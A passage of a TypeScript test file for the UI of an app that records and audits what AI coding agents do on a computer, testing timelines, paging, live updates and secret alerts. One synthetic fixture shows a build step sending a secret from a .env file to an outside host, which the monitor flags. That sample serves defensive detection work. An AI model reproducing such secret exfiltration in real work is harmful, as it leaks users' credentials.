import { act, cleanup, fireEvent, render, renderHook, screen, waitFor, within } from "@testing-library/react";
import type { FileState } from "./secrets";
import userEvent from "@testing-library/user-event";
import { clearMocks } from "@tauri-apps/api/mocks";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import { mockApp, tell } from "../../app-mock";
import { OfAgent, Page, recorded, useCount } from ".";
import { clock, shortClock } from "../../lib/clock";
import type { Others } from "./recordings-state";
import { isMore, readNew, readOn as goOn, type Part } from "./recordings-conversations";
import { withOlder } from "./recordings-model";
import type { Here } from "./this-computer";

const jsonl = (rows: unknown[]): string => rows.map((r) => JSON.stringify(r)).join("\n");

/** A short recording: a few actions, two of which say nothing on their own. */
const body = jsonl([
  { t: 500_000, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
  { t: 600_000, pid: 1, do: "start", child: 5 },
  { t: 1_000_000, pid: 5, do: "args", args: ["make", "build"] },
  { t: 2_000_000, pid: 5, do: "open_write", path: "/p/out.txt" },
  { t: 3_000_000, pid: 5, do: "content", of: "sent", name: "api.test:443", bytes: 12, text: "hi", holds: ["/p/.env"] },
  { t: 4_000_000, pid: 5, do: "read", path: "/usr/lib/x" },
  { t: 5_000_000, pid: 5, do: "end", code: 0, signal: 0 },
]);

/** The first line of every long recording here. */
const begin = jsonl([{ t: 1, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" }]);

/** Only rows that say nothing on their own, so the detail shows its empty state. */
const silent = jsonl([{ t: 1_000_000, pid: 1, do: "summary", rows: 1 }]);

const complete = {
  id: "rec_1",
  name: "a.jsonl",
  agent: "Codex",
  computer: "dev-laptop",
  folder: "/home/dana/invoices",
  lines: 5,
  files: 1,
  sites: 0,
  ended: true,
  changed_at: null as string | null,
  cut_at: null as string | null,
  secret_reads: [] as string[],
  secret_tries: [] as string[],
  secret_blocks: [] as string[],
  secret_sent_to: [] as string[],
  computer_id: "rcc_1",
  conversation: null as { body: string; count: number } | null,
  began_at: "2026-12-26T10:00:00Z",
  last_at: "2026-12-26T10:35:12Z",
};
const changed = { ...complete, id: "rec_2", agent: "Claude Code", folder: "", changed_at: "2026-12-26T11:00:00Z" };
const cut = { ...complete, id: "rec_3", cut_at: "2026-12-26T11:30:00Z" };
const running = { ...complete, id: "rec_4", ended: false };

let features: string[];
let recordings: Array<
  typeof complete & {
    secret_others?: Others[];
    calls?: number;
    open?: boolean;
    working?: boolean;
    title?: string | null;
    site_names?: string[];
  }
>;
/** Each recording's body, split into the pages the server would send; the default is one page. */
let bodies: Record<string, string[]>;
let listFails: boolean;
let olderFails: boolean;
let here: Here | null;
/** How the files an agent was blocked from are now, by path. */
let states: Record<string, FileState>;
let findings: object | undefined;
/** Whether each list was asked of this computer only. */
let free: boolean[];
/** Whether each was asked because of the recorder's news only. */
let news: boolean[];
let offline: boolean;
let pageFails: boolean;
/** What was written since, by recording, and where each was read on from. */
let since: Record<string, { body: string; next: number | null; end: number } | undefined>;
let readOn: [string, number][];
/** How often the server was asked for the plan. */
let plans: number;
/** After which recordings older ones were asked for. */
let asked: string[];
/** What was searched for, in order, and what the server answers to a search. */
let looked: Record<string, string>[];
let found: Array<typeof complete & { matches?: { kind: string; body: string; times: number }[] }> | undefined;

beforeEach(() => {
  features = ["security_watch"];
  recordings = [complete, changed];
  bodies = {};
  listFails = false;
  olderFails = false;
  here = null;
  states = {};
  findings = undefined;
  free = [];
  news = [];
  offline = false;
  pageFails = false;
  since = {};
  readOn = [];
  plans = 0;
  asked = [];
  looked = [];
  found = undefined;
  localStorage.clear();
  mockApp((command: string, args?: unknown) => {
    if (command === "plugin:recordings|recordings_list") {
      if (listFails) throw new Error("the recorder is unreachable");
      const { before: last, looking } = args as { before?: { id: string }; looking?: Record<string, string> };
      const before = last?.id;
      if (before && olderFails) throw new Error("the recorder is unreachable");
      free.push((args as { free: boolean }).free);
      news.push((args as { local: boolean }).local);
      if (before) asked.push(before);
      if (looking) {
        looked.push(looking);
        return found ?? recordings.filter((r) => !looking.agent || looking.agent.split("\n").includes(r.agent));
      }
      // Two hundred at a time, as the server.
      const from = before ? recordings.findIndex((r) => r.id === before) + 1 : 0;
      return recordings.slice(from, from + 200);
    }
    if (command === "plugin:recordings|recorder_here") return here;
    if (command === "plugin:findings|found") return findings;
    if (command === "plugin:findings|states")
      return (args as { of: { what: string; at: number }[] }).of.map(
        (f) => states[`${f.what} ${f.at}`] ?? states[f.what] ?? null,
      );
    if (command === "plugin:recordings|recording_page") {
      const { id, before, after } = args as { id: string; before?: number; after?: number };
      if (after !== undefined) {
        readOn.push([id, after]);
        if (pageFails) throw new Error("the recorder is busy");
        return since[id];
      }
      if (pageFails && before) throw new Error("the server is busy");
      const pages = bodies[id] ?? [body];
      // From the end back, and with the newest page how the recording began.
      const at = Math.min(before ?? pages.length, pages.length) - 1;
      return { body: pages[at], next: at || null, end: 100, ...(!before && at > 0 && { start: { body: begin } }) };
    }
    if (command === "api") {
      const { path } = args as { path: string };
      if (offline) throw { kind: "unavailable", message: "The server could not be reached." };
      if (path.startsWith("/v1/entitlements")) plans++;
      if (path.startsWith("/v1/entitlements")) return { status: 200, body: JSON.stringify({ features }) };
      return { status: 204, body: "" };
    }
    return undefined;
  });
});
afterEach(async () => {
  cleanup();
  await new Promise((r) => setTimeout(r));
  clearMocks();
});

test("on Free the recordings of this computer show, and the server is not asked for any", async () => {
  features = [];
  here = { state: "on", current: true, id: null, sends: false, blocks: null };
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(2);
  expect(screen.getByText("This computer is recorded. Recordings stay on this computer.")).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: "Connect" })).not.toBeInTheDocument();
  expect(free).toEqual([true]);
});

test("without the server it goes by the plan it last heard of", async () => {
  offline = true;
  const { unmount } = render(<Page go={() => {}} />);
  expect(await screen.findByRole("alert")).toBeInTheDocument();
  unmount();
  localStorage.setItem("locksmith.recordings.plan", "computer");
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(2);
  expect(free).toEqual([true]);
});

test("with no recordings it says how to start", async () => {
  recordings = [];
  render(<Page go={() => {}} />);
  expect(await screen.findByText("No recordings yet")).toBeInTheDocument();
});

test.each([
  ["no recordings", []],
  ["recordings", [complete]],
])("with %s it always says what Agent Audit still needs", async (_, some) => {
  recordings = some;
  here = { state: "needs_access", current: true, id: "rcc_1", sends: true, blocks: null };
  render(<Page go={() => {}} />);
  expect(await screen.findByText("Agent Audit needs Full Disk Access")).toBeInTheDocument();
  expect(screen.getByRole("button", { name: "Open System Settings" })).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: "Close" })).not.toBeInTheDocument();
});

test("when the recordings cannot be loaded it shows the error", async () => {
  listFails = true;
  render(<Page go={() => {}} />);
  expect(await screen.findByText("the recorder is unreachable")).toBeInTheDocument();
});

/** Presses "Load more" under a long list, found by its text: a search by role reads the style of every element in it. */
const more = async (times = 1) => {
  for (let i = 0; i < times; i++) await userEvent.click(await screen.findByText("Load more"));
};
const cards = async () => {
  await screen.findByRole("list", { name: "What the agent did" });
  const lists = screen.getAllByRole("list", { name: /^Recordings of / });
  return lists.flatMap((l) => [...l.children] as HTMLElement[]);
};

test("each recording has the project's name, its agent, when it began and how long it is", async () => {
  const now = new Date().toISOString();
  recordings = [complete, changed, cut, { ...running, last_at: now }, { ...running, id: "rec_quiet" }];
  render(<Page go={() => {}} />);
  const items = await cards();
  expect(items).toHaveLength(5);
  for (const words of ["invoices", "Codex, 35m 12s", ":00 AM"]) expect(items[0]).toHaveTextContent(words);
  // One without a folder goes by its agent.
  expect(items[1]).toHaveTextContent("Claude Code");
  expect(items[1]).toHaveTextContent("Tampered");
  expect(items[2]).toHaveTextContent("Interrupted");
  expect(items[3]).toHaveTextContent("Running");
  // The ring turns in the chip, and only while the agent runs.
  const turning = (i: number) => items[i]!.querySelector("[data-slot=badge] [data-slot=spinner]");
  expect(turning(3)).toBeInTheDocument();
  expect(turning(4)).toBeNull();
  // Only what runs turns.
  expect(items.map((i) => i.querySelectorAll('[data-slot="spinner"]').length)).toEqual(
    items.map((_, n) => (n === 3 ? 1 : 0)),
  );
  expect(items[4]).toHaveTextContent("Inactive");
});

test("time counts only while the agent works, and one that waits says since when", async () => {
  vi.useFakeTimers({ toFake: ["Date", "setInterval", "clearInterval"], now: Date.parse("2026-12-27T09:05:00Z") });
  try {
    const began_at = "2026-12-27T09:00:00Z";
    const open = { ...running, began_at, open: true };
    recordings = [
      // A build that writes nothing for minutes, one that does not say whether it works, and one that is done.
      { ...open, last_at: "2026-12-27T09:02:00Z", working: true },
      { ...open, id: "rec_unsaid", last_at: "2026-12-27T09:04:59Z" },
      { ...open, id: "rec_waits", last_at: "2026-12-27T09:02:00Z", working: false },
    ];
    render(<Page go={() => {}} />);
    const items = await cards();
    const shows = (...all: string[]) => all.forEach((x, i) => expect(items[i]).toHaveTextContent(x));
    shows("Codex, 5m", "Codex, 5m", "Codex, 3m ago");
    shows("Running", "Running", "Idle");
    act(() => void vi.advanceTimersByTime(7000));
    shows("Codex, 5m 7s", "Codex, 5m 7s", "Codex, 3m ago");
    act(() => void vi.advanceTimersByTime(60_000));
    shows("Codex, 6m 7s", "Codex, 1m ago", "Codex, 4m ago");
    shows("Running", "Idle", "Idle");
  } finally {
    vi.useRealTimers();
  }
});

test("a conversation that was taken up again is one entry, with all its runs", async () => {
  const talk = { conversation: { body: "019b", count: 1 } };
  const run = (t: number, what: string) =>
    jsonl([
      JSON.parse(begin),
      { t: t * 1e9, pid: 1, do: "start", child: 5 },
      { t: t * 1e9, pid: 5, do: "args", args: [what] },
    ]);
  recordings = [
    { ...complete, ...talk, id: "rec_b", began_at: "2026-12-27T09:00:00Z", last_at: "2026-12-27T09:00:05Z" },
    changed,
    { ...complete, ...talk, id: "rec_a", secret_reads: ["/p/.env"] },
  ];
  bodies = { rec_a: [run(1, "ls")], rec_b: [run(9, "make")] };
  render(<Page go={() => {}} />);
  const items = await cards();
  expect(items).toHaveLength(2);
  expect(items[0]).toHaveTextContent("Codex, 5s");
  expect(items[0]).toHaveTextContent("Read .env");
  await userEvent.click(within(items[1]!).getByRole("button"));
  await userEvent.click(within(items[0]!).getByRole("button"));
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  await waitFor(() => expect(within(timeline).getAllByRole("button").length).toBeGreaterThan(3));
  expect(
    within(timeline)
      .getAllByRole("button")
      .map((b) => b.textContent),
  ).toEqual(["Ran make", "Codex started", "Ran ls", "Codex started"]);
  expect(looked.at(-1)).toEqual({ conversation: "019b" });
});

test("the newest is on top, also among the conversations of an agent that stayed open", async () => {
  const talk = (body: string, began_at: string) => ({
    ...complete,
    conversation: { body, count: 3 },
    folder: `/p/${body}`,
    began_at,
    last_at: began_at,
  });
  recordings = [
    { ...changed, folder: "/p/short", began_at: "2026-12-27T15:00:00Z" },
    talk("first", "2026-12-27T13:38:56Z"),
    talk("second", "2026-12-27T13:54:59Z"),
    talk("third", "2026-12-28T09:00:00Z"),
  ];
  render(<Page go={() => {}} />);
  const items = await cards();
  expect(items.map((i) => /first|second|third|short/.exec(i.textContent!)?.[0])).toEqual([
    "third",
    "short",
    "second",
    "first",
  ]);
  // The newest is the one that is open.
  expect(await screen.findByRole("heading", { name: "third" })).toBeInTheDocument();
});

test("the page ends where the window does, so each side scrolls on its own", async () => {
  const high = vi.spyOn(Element.prototype, "clientHeight", "get").mockReturnValue(700);
  render(
    <main style={{ paddingBottom: 28 }}>
      <Page go={() => {}} />
    </main>,
  );
  const [first] = await cards();
  const page = first!.closest("main")!.firstElementChild!;
  expect(page).toHaveStyle({ height: "700px", marginBottom: "-28px" });
  high.mockReturnValue(500);
  fireEvent(window, new Event("resize"));
  expect(page).toHaveStyle({ height: "500px" });
  const sides = page.querySelectorAll(".overflow-y-auto");
  expect(sides).toHaveLength(2);
  expect(sides[0]).toContainElement(first!);
  expect(sides[1]).toContainElement(screen.getByRole("list", { name: "What the agent did" }));
  high.mockRestore();
});

test("a long command is cut, and the whole of it is in a tooltip", async () => {
  const long = `cd /p; ${"gh api repos/x/y | tail -3; ".repeat(40)}echo end`;
  bodies = {
    rec_1: [
      jsonl([
        JSON.parse(begin),
        { t: 2e9, pid: 1, do: "start", child: 5 },
        { t: 2e9, pid: 5, do: "args", args: ["bash", "-c", long] },
      ]),
    ],
  };
  recordings = [complete];
  const tall = vi.spyOn(Element.prototype, "scrollWidth", "get").mockReturnValue(0);
  render(<Page go={() => {}} />);
  const text = await screen.findByText(
    (_, el) => el?.tagName === "SPAN" && el.classList.contains("truncate") && !!el.textContent?.endsWith("echo end"),
  );
  await userEvent.hover(text);
  await new Promise((r) => setTimeout(r, 400));
  // All of it is on the page.
  expect(screen.queryByRole("tooltip")).toBeNull();
  await userEvent.unhover(text);
  tall.mockReturnValue(900);
  await userEvent.hover(text);
  expect(await screen.findByRole("tooltip")).toHaveTextContent(/^cd \/p; .*echo end$/);
  tall.mockRestore();
});

test("recordings are under the day they began", async () => {
  const at = (days: number) => new Date(Date.now() - days * 86_400_000).toISOString();
  recordings = [0, 1, 40].map((d) => ({ ...complete, id: `rec_${d}`, began_at: at(d), last_at: at(d) }));
  render(<Page go={() => {}} />);
  expect(await screen.findByRole("list", { name: "Recordings of Today" })).toBeInTheDocument();
  expect(screen.getByRole("list", { name: "Recordings of Yesterday" })).toBeInTheDocument();
  expect(await cards()).toHaveLength(3);
});

test("a line has the time of its latest command, and keeps the hooks apart until they are asked for", async () => {
  const at = (s: number) => s * 1e9;
  const ran = (s: number, pid: number, ...args: string[]) => [
    { t: at(s), pid: 1, do: "start", child: pid },
    { t: at(s), pid, do: "args", args },
  ];
  const told = (s: number, what: string, id: string, more = {}) => ({
    t: at(s),
    pid: 90,
    do: what,
    agent: "codex",
    session: "s",
    id,
    tool: "Bash",
    ...more,
  });
  bodies = {
    rec_1: [
      jsonl([
        { t: 1, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
        ...ran(121, 2, "node", "hook.js"),
        { t: at(121), pid: 2, do: "open_write", path: "/home/dana/log.txt" },
        told(122, "call", "a", { asks: ["ls"] }),
        ...ran(122, 3, "ls"),
        told(123, "answer", "a"),
        told(180, "call", "b", { asks: ["make all"] }),
        ...ran(180, 4, "make", "all"),
        told(181, "answer", "b"),
      ]),
    ],
  };
  recordings = [complete];
  render(<Page go={() => {}} />);
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  const line = within(timeline).getByRole("button", { name: "Ran ls and make all" });
  const item = line.closest("li")!;
  expect(item).toHaveTextContent(clock(180_000));
  expect(item).toHaveTextContent("1 by hooks");
  expect(item).toHaveTextContent("Changed log.txt");
  expect(screen.getByRole("group", { name: "Summary" })).toHaveTextContent("2 commands");
  await userEvent.click(line);
  const steps = within(timeline).getByRole("list", { name: "Ran ls and make all" });
  expect(steps).not.toHaveTextContent("node hook.js");
  await userEvent.click(within(steps).getByRole("button", { name: "Show 1 command by hooks and the agent itself" }));
  expect(steps).toHaveTextContent("node hook.js");
});

test("the timeline is short, and every action is there on a click", async () => {
  recordings = [complete];
  render(<Page go={() => {}} />);
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  expect(timeline).toHaveTextContent("Codex started");
  expect(screen.getByRole("region", { name: "Secrets" })).toHaveTextContent("1 secret was sent out");
  const leak = within(timeline).getByRole("button", { name: "Sent a secret from .env to api.test" });
  expect(timeline).toHaveTextContent("By make build");
  expect(timeline).not.toHaveTextContent("/p/out.txt");
  await userEvent.click(leak);
  const steps = within(timeline).getByRole("list", { name: "Sent a secret from .env to api.test" });
  expect(steps).toHaveTextContent("make build");
  expect(steps).toHaveTextContent("Wrote out.txt");
  await userEvent.click(within(steps).getByRole("button", { name: "Show every action" }));
  expect(within(steps).getByRole("list", { name: "Every action" })).toHaveTextContent(
    "Sent to api.test:443, 12 bytes, with a secret from /p/.env",
  );
  expect(steps).toHaveTextContent("hi");
  await userEvent.click(within(steps).getByRole("button", { name: "Hide every action" }));
  await userEvent.click(leak);
  await waitFor(() => expect(timeline).not.toHaveTextContent("Wrote out.txt"));
});

test("what failed, how long it took and what the user asked are in the timeline", async () => {
  recordings = [{ ...complete, id: "rec_f" }];
  const s = 1e9;
  const many = Array.from({ length: 15 }, (_, i) => ({ t: 3 * s + i, pid: 5, do: "create", path: `/p/f${i}` }));
  bodies = {
    rec_f: [
      jsonl([
        { t: s, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
        { t: s, pid: 1, do: "args", args: ["codex", "-p", "Fix the test please"] },
        { t: 2 * s, pid: 1, do: "start", child: 5 },
        { t: 2 * s, pid: 5, do: "args", args: ["npm", "test"] },
        { t: 2 * s, pid: 5, do: "connect", to: "1.2.3.4:443", host: "a.test", proto: "tcp" },
        { t: 2 * s, pid: 5, do: "connect", to: "1.2.3.5:443", host: "b.test", proto: "tcp" },
        ...many,
        { t: 92 * s, pid: 5, do: "end", code: 1, signal: 0 },
      ]),
    ],
  };
  render(<Page go={() => {}} />);
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  for (const words of [
    "Fix the test please",
    "Ran npm test",
    "Failed",
    "Changed f0, f1 and 13 more",
    "2 sites reached",
    "1m 30s",
  ])
    expect(timeline).toHaveTextContent(words);
  await userEvent.click(within(timeline).getByRole("button", { name: "Ran npm test" }));
  expect(timeline).toHaveTextContent("Failed with code 1");
  // What its rows say is not said above them too.
  expect(timeline).not.toHaveTextContent("Changed f0, f1 and 13 more");
  const did = within(timeline).getByRole("list", { name: "What it did" });
  expect(within(did).getAllByRole("listitem")).toHaveLength(8);
  expect(did).toHaveTextContent("Created f0");
  await userEvent.click(within(timeline).getByRole("button", { name: "Show 9 more" }));
  expect(within(did).getAllByRole("listitem")).toHaveLength(17);
  expect(did).toHaveTextContent("Reached b.test");
  await userEvent.click(within(timeline).getByRole("button", { name: "Show every action" }));
  const actions = within(timeline).getByRole("list", { name: "Every action" });
  expect(within(actions).getAllByRole("listitem")).toHaveLength(12);
  await userEvent.click(within(timeline).getByRole("button", { name: "Show 5 more actions" }));
  expect(within(actions).getAllByRole("listitem")).toHaveLength(17);
});

test("an agent leads to its own recordings on this computer", async () => {
  recordings = [complete, changed, { ...cut, id: "rec_5", agent: "Codex CLI", folder: "/home/dana/shop" }];
  here = { state: "on", current: true, id: "rcc_1", sends: true, blocks: null };
  const go = vi.fn();
  const { unmount } = render(<OfAgent agent={{ name: "Claude Code", since: 1 }} go={go} />);
  const icon = await screen.findByRole("button", { name: "Recordings of Claude Code" });
  expect(icon).toHaveTextContent("");
  await waitFor(() => expect(icon.querySelector("svg")).toHaveClass("text-primary"));
  await userEvent.hover(icon);
  expect(await screen.findByRole("tooltip")).toHaveTextContent(/^Recording$/);
  await userEvent.click(icon);
  expect(go).toHaveBeenCalledWith("recordings");
  unmount();
  render(<Page go={() => {}} />);
  await waitFor(async () => expect(await cards()).toHaveLength(1));
  expect((await cards())[0]).toHaveTextContent("Claude Code");
  await userEvent.click(screen.getByRole("button", { name: "Clear filters" }));
  await waitFor(async () => expect(await cards()).toHaveLength(3));
});

test("an agent that runs while nothing records it is not called recorded", async () => {
  here = { state: "needs_access", current: true, id: "rcc_1", sends: true, blocks: null };
  render(<OfAgent agent={{ name: "Claude Code", since: 1 }} go={() => {}} />);
  await userEvent.hover(await screen.findByRole("button", { name: "Recordings of Claude Code" }));
  expect(await screen.findByRole("tooltip")).toHaveTextContent(/^Recordings$/);
});

test("a recording with no meaningful actions shows an empty detail", async () => {
  recordings = [{ ...complete, id: "rec_s" }];
  bodies = { rec_s: [silent] };
  render(<Page go={() => {}} />);
  expect(await screen.findByText("Nothing to show")).toBeInTheDocument();
});

test("a changed recording warns when opened, and notes a cut recorder", async () => {
  recordings = [complete, changed, cut];
  render(<Page go={() => {}} />);
  const items = await cards();
  await userEvent.click(within(items[1]!).getByRole("button"));
  expect(await screen.findByText(/changed on the computer after it was written/)).toBeInTheDocument();
  await userEvent.click(within(items[2]!).getByRole("button"));
  expect(await screen.findByText(/The recorder was stopped while the agent worked/)).toBeInTheDocument();
});

const step = (t: number, what: string, pad = "") =>
  jsonl([
    { t: t * 1e9, pid: t, do: "args", args: [what] },
    { t: t * 1e9, pid: 1, do: "summary", rows: 1, pad },
  ]);
const long = "x".repeat(6_000_000);

test("the newest is on top, also when the server sends the recording in parts", async () => {
  recordings = [{ ...complete, id: "rec_p" }];
  const asked = jsonl([
    { t: 1e9, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
    { t: 1e9, pid: 1, do: "args", args: ["codex", "-p", "Fix the test please"] },
  ]);
  bodies = { rec_p: [asked, jsonl([{ t: 2e9, pid: 1, do: "start", child: 3 }]), step(3, "ls")] };
  render(<Page go={() => {}} />);
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  expect(screen.getByText("Newest first")).toBeInTheDocument();
  const text = timeline.textContent!;
  expect(text).toContain("Ran ls");
  expect(text.indexOf("Ran ls")).toBeLessThan(text.indexOf("Fix the test please"));
  expect(screen.queryByRole("button", { name: "Load more" })).not.toBeInTheDocument();
});

test("a very long recording opens at its newest actions, and loads older ones at the bottom", async () => {
  recordings = [{ ...complete, id: "rec_p" }];
  bodies = { rec_p: [step(1, "one"), step(2, "two"), step(3, "three", long)] };
  render(<Page go={() => {}} />);
  const newest = await screen.findByRole("button", { name: "Ran three" });
  expect(screen.getByRole("group", { name: "Summary" })).toHaveTextContent(/^Since/);
  expect(screen.getByText("Older actions are not loaded yet.")).toBeInTheDocument();
  const more = screen.getByRole("button", { name: "Load more" });
  expect(newest.compareDocumentPosition(more) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
  await userEvent.click(more);
  await screen.findByRole("button", { name: "Ran two and three" });
  await userEvent.click(screen.getByRole("button", { name: "Load more" }));
  await userEvent.click(await screen.findByRole("button", { name: "Ran 3 commands" }));
  const steps = [...screen.getByRole("list", { name: "Ran 3 commands" }).children];
  expect(steps.map((s) => s.querySelector("code")!.textContent)).toEqual(["three", "two", "one"]);
  expect(screen.queryByRole("button", { name: "Load more" })).not.toBeInTheDocument();
  expect(screen.getByRole("group", { name: "Summary" })).not.toHaveTextContent("Since");
});

test("what an agent does shows by itself, in the list and in what is open", async () => {
  features = [];
  recordings = [{ ...running, id: "rec_p", lines: 2 }];
  bodies = { rec_p: [step(1, "one")] };
  render(<Page go={() => {}} />);
  await screen.findByRole("button", { name: "Ran one" });
  recordings = [{ ...running, id: "rec_p", lines: 4, last_at: "2026-12-26T10:36:00Z", secret_blocks: ["/p/.env"] }];
  since = { rec_p: { body: `${step(2, "two")}\n`, next: null, end: 160 } };
  await tell("live", ["recordings"]);
  expect(await screen.findByRole("button", { name: "Ran one and two" })).toBeInTheDocument();
  expect((await cards())[0]).toHaveTextContent(/blocked/i);
  // It goes on after what it has, and only when there is more.
  expect(readOn).toEqual([["rec_p", 100]]);
  await tell("live", ["recordings"]);
  await waitFor(() => expect(free.length).toBeGreaterThan(2));
  expect(readOn).toHaveLength(1);
});

test("news from this computer asks the server for nothing", async () => {
  features = [];
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(2);
  const before = plans;
  recordings = [complete];
  await tell("live", ["recordings"]);
  await waitFor(async () => expect(await cards()).toHaveLength(1));
  expect(plans).toBe(before);
});

test("a recording that a new one pushes off the first page stays, once more is shown", async () => {
  features = [];
  const many = (n: number) =>
    Array.from({ length: n }, (_, i) => ({ ...complete, id: `rec_${i}`, folder: `/p/work-${i}` }));
  recordings = many(203);
  render(<Page go={() => {}} />);
  await cards();
  // More of what is here first, and then what is asked for.
  await more(6);
  await waitFor(async () => expect(await cards()).toHaveLength(203));
  recordings = [{ ...running, id: "rec_new", began_at: "2026-12-26T12:00:00Z" }, ...recordings];
  await tell("live", ["recordings"]);
  await waitFor(async () => expect(await cards()).toHaveLength(204));
});

test("a run that began since and is longer than a page can be read back to its beginning", async () => {
  const run = (id: string, day: number): Part => ({
    ...complete,
    id,
    conversation: { body: "talk", count: 2 },
    began_at: `2026-12-${day}T10:00:00Z`,
  });
  const [old, later] = [run("rec_a", 20), run("rec_b", 21)];
  const lines = (id: string, before?: number) =>
    Promise.resolve({ body: step(before ? 2 : 3, id), next: id === "rec_b" && !before ? 1 : null, end: 9 });
  const had = { runs: [old], read: [withOlder(undefined, await lines("rec_a"))] };
  const now = (await readNew(had, [later, old], (id) => lines(id)))!;
  expect(now.runs.map((r) => r.id)).toEqual(["rec_b", "rec_a"]);
  expect(isMore(now.read, now.runs)).toBe(true);
  let all = now.read;
  while (isMore(all, now.runs)) await goOn(all, now.runs, lines, (read) => ((all = read), true));
  expect(all.map((l) => l.next)).toEqual([null, null]);
});

/** A line that says nothing, of so many million characters. */
const heavy = (t: number, millions: number) =>
  JSON.stringify({ t: t * 1_000_000, pid: 1, do: "nothing", pad: "x".repeat(millions * 1e6) });

test("what is loaded while an agent goes on is bounded, from the oldest run on, unless older actions were asked for", async () => {
  const run = (id: string, day: number, lines = 1): Part => ({
    ...complete,
    id,
    lines,
    conversation: { body: "talk", count: 1 },
    began_at: `2026-12-${day}T10:00:00Z`,
  });
  const [old, later] = [run("rec_a", 20), run("rec_b", 21)];
  const first = (t: number, millions: number) =>
    withOlder(undefined, { body: `${heavy(t, millions)}\n`, next: null, end: 1 });
  const had = { runs: [later, old], read: [first(5, 4), first(1, 4)] };
  const now = [run("rec_b", 21, 2), old];
  const newer = () => Promise.resolve({ body: `${heavy(6, 2)}\n`, next: null, end: 2 });
  const next = (await readNew(had, now, newer))!;
  // Six million and a little more: the older run goes, and then the first page of the newer one.
  expect(next.read.map((l) => [l.next, l.rows.map((r) => r.t)])).toEqual([[1, [6_000_000]]]);
  expect(isMore(next.read, next.runs)).toBe(true);
  const asked = (await readNew({ ...had, asked: true }, now, newer))!;
  expect(asked.read.map((l) => l.rows.length)).toEqual([2, 1]);
  // Less than that stays as it is.
  const little = { runs: [later, old], read: [first(5, 2), first(1, 4)] };
  expect((await readNew(little, now, newer))!.read.map((l) => l.rows.length)).toEqual([2, 1]);
});

test("the oldest actions of a recording that goes on for long go, its secrets stay, and all of it can be loaded again", async () => {
  features = [];
  recordings = [{ ...running, id: "rec_p", lines: 3, secret_reads: ["/p/.env"] }];
  const secret = { t: 1_100_000, pid: 5, do: "secret_read", path: "/p/.env", program: "node" };
  const beginning = [begin, step(2, "one"), JSON.stringify(secret), heavy(1, 7)].join("\n");
  bodies = { rec_p: [beginning] };
  render(<Page go={() => {}} />);
  await waitFor(() => expect(screen.getByRole("list", { name: "What the agent did" })).toHaveTextContent("one"));
  const goesOn = async (n: number, name: string, millions: number, from: number) => {
    recordings = [{ ...recordings[0]!, lines: 3 + n, last_at: `2026-12-26T10:36:0${n}Z` }];
    since = { rec_p: { body: `${step(n, name)}\n${heavy(n, millions)}\n`, next: null, end: from } };
    await tell("live", ["recordings"]);
  };
  await goesOn(3, "two", 3, 1);
  expect(await screen.findByRole("button", { name: "Ran two" })).toBeInTheDocument();
  expect(screen.getByText("Older actions are not loaded yet.")).toBeInTheDocument();
  expect(screen.getByRole("list", { name: "What the agent did" })).not.toHaveTextContent("one");
  expect(screen.getAllByText(/\.env/).length).toBeGreaterThan(0);
  // The page before is the one that was there.
  await userEvent.click(screen.getByRole("button", { name: "Load more" }));
  await waitFor(() => expect(screen.getByRole("list", { name: "What the agent did" })).toHaveTextContent("one"));
  expect(screen.queryByText("Older actions are not loaded yet.")).not.toBeInTheDocument();
  // They were asked for, so now they stay.
  await goesOn(4, "three", 3, 2);
  await waitFor(() => expect(screen.getByRole("list", { name: "What the agent did" })).toHaveTextContent("three"));
  expect(screen.getByRole("list", { name: "What the agent did" })).toHaveTextContent("one");
});

test("what cannot be read now is read with the next news", async () => {
  features = [];
  recordings = [{ ...running, id: "rec_p", lines: 2 }];
  bodies = { rec_p: [step(1, "one")] };
  render(<Page go={() => {}} />);
  await screen.findByRole("button", { name: "Ran one" });
  pageFails = true;
  recordings = [{ ...running, id: "rec_p", lines: 4 }];
  since = { rec_p: { body: `${step(2, "two")}\n`, next: null, end: 160 } };
  await tell("live", ["recordings"]);
  await waitFor(() => expect(readOn).toHaveLength(1));
  expect(screen.getByRole("button", { name: "Ran one" })).toBeInTheDocument();
  pageFails = false;
  await tell("live", ["recordings"]);
  expect(await screen.findByRole("button", { name: "Ran one and two" })).toBeInTheDocument();
});

test("a recording that was open before shows at once, and goes on from there", async () => {
  features = [];
  recordings = [{ ...running, id: "rec_p", lines: 2 }];
  bodies = { rec_p: [step(1, "one")] };
  const first = render(<Page go={() => {}} />);
  await screen.findByRole("button", { name: "Ran one" });
  first.unmount();
  // Were it read from the start, this is what it would say.
  bodies = { rec_p: [step(1, "anew")] };
  recordings = [{ ...running, id: "rec_p", lines: 4 }];
  since = { rec_p: { body: `${step(2, "two")}\n`, next: null, end: 160 } };
  render(<Page go={() => {}} />);
  expect(await screen.findByRole("button", { name: "Ran one" })).toBeInTheDocument();
  expect(await screen.findByRole("button", { name: "Ran one and two" })).toBeInTheDocument();
  expect(readOn).toEqual([["rec_p", 100]]);
});

test("a recording of which much was missed is read anew from its end", async () => {
  features = [];
  recordings = [{ ...running, id: "rec_p", lines: 2 }];
  bodies = { rec_p: [step(1, "one")] };
  const first = render(<Page go={() => {}} />);
  await screen.findByRole("button", { name: "Ran one" });
  first.unmount();
  bodies = { rec_p: [step(9, "nine")] };
  recordings = [{ ...running, id: "rec_p", lines: 9000 }];
  render(<Page go={() => {}} />);
  expect(await screen.findByRole("button", { name: "Ran nine" })).toBeInTheDocument();
  expect(readOn).toEqual([]);
});

test("the plan that is known is used at once, and a new one brings its own list", async () => {
  features = [];
  const first = render(<Page go={() => {}} />);
  await cards();
  first.unmount();
  free = [];
  features = ["security_watch"];
